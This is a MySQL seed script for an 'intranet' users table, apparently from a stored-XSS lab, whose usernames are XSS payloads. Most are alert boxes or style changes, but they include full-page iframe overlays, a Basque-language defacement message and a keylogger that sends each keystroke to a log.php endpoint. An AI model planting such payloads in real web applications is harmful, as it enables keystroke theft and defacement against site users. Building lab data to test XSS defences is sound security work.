CREATE DATABASE IF NOT EXISTS intranet CHARACTER SET utf8mb4 COLLATE utf8mb4_general_ci;
USE intranet;

CREATE TABLE users (
    id INT AUTO_INCREMENT PRIMARY KEY,
    username VARCHAR(500) NOT NULL UNIQUE,
    nombre VARCHAR(500) NOT NULL,
    apellido VARCHAR(500) NOT NULL,
    role VARCHAR(500) NOT NULL,
    dn VARCHAR(500) NOT NULL,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    password VARCHAR(500) NOT NULL
);

INSERT INTO users (id, username, nombre, apellido, role, dn, password) VALUES
(101,'<script>alert(\'XSS\');</script>','asdasd','asdsad','','',''),
(102,'<img src=x onerror=alert(\'XSS OMG\')>','asdasd','asdsad','','',''),
(103,'<details open ontoggle=alert(1)>','asdasd','asdsad','','',''),
(104,'<iframe src=\"https://web.archive.org/\" style=\"fixed; top:0; left:0; width:100%; height:100%; border:none;\"></iframe>','asdasd','asdsad','','',''),
(105,'<iframe src=\"https://www.youtube.com/watch?v=lpXKkClTI5k/\" style=\"fixed; top:0; left:0; width:100%; height:100%; border:none;\"></iframe>','asdasd','asdsad','','',''),
(106,'<iframe src=\"https://www.uni.eus/es/\" style=\"fixed; top:0; left:0; width:100%; height:100%; border:none;\"></iframe>','asdasd','asdsad','','',''),
(107,'<input type=\"text\" value=\"AUPA!\" onmouseover=\"alert(\'XSS 67676767\')\">','asdasd','asdsad','','',''),
(108,'<img src=\"x\" onerror=\"\n let input = document.getElementById(\'inUserIdSearch\');\n if (input) {\n input.onkeyup = function(e) {\n new Image().src = \'http://intranet.payo.eus/log.php?key=\' + e.key;\n };\n }\n\">','asdasd','asdsad','','',''),
(109,'<img src=x onerror="document.body.style.background=\'#141d2b\'">','asdasd','asdsad','','',''),
(110,'<img src=x onerror="document.querySelector(\'.login-page\').style.backgroundImage=\'url(https://cystory-images.s3.amazonaws.com/iStock_000073075477_Medium.jpg)\';document.querySelector(\'.card\').style.backgroundSize=\'cover\';document.querySelector(\'.card\').style.backgroundPosition=\'center\'">','asdasd','asdsad','','',''), 
(111,'<img src=x onerror="document.getElementById(\'divMain\').innerHTML=\'<h1 style=color:red>WEB ORRI HAU HACKEATU DUGU PAYITOS 💀</h1>\'">','asdasd','asdsad','','',''),
(112,'<script>alert(\'XSS\ 1\');</script>','asdasd','asdsad','','',''),
(113,'<script>alert(\'XSS\ 2\');</script>','asdasd','asdsad','','',''),
(114,'<script>alert(\'XSS\ 3\');</script>','asdasd','asdsad','','',''),
(115,'<script>alert(\'XSS\ 4\');</script>','asdasd','asdsad','','',''),
(116,'<script>alert(\'XSS\ 5\');</script>','asdasd','asdsad','','',''),
(117,'<script>alert(\'XSS\ 6\');</script>','asdasd','asdsad','','',''),
(118,'<script>alert(\'XSS\ 7\');</script>','asdasd','asdsad','','',''),
(119,'<script>alert(\'XSS\ 8\');</script>','asdasd','asdsad','','','');
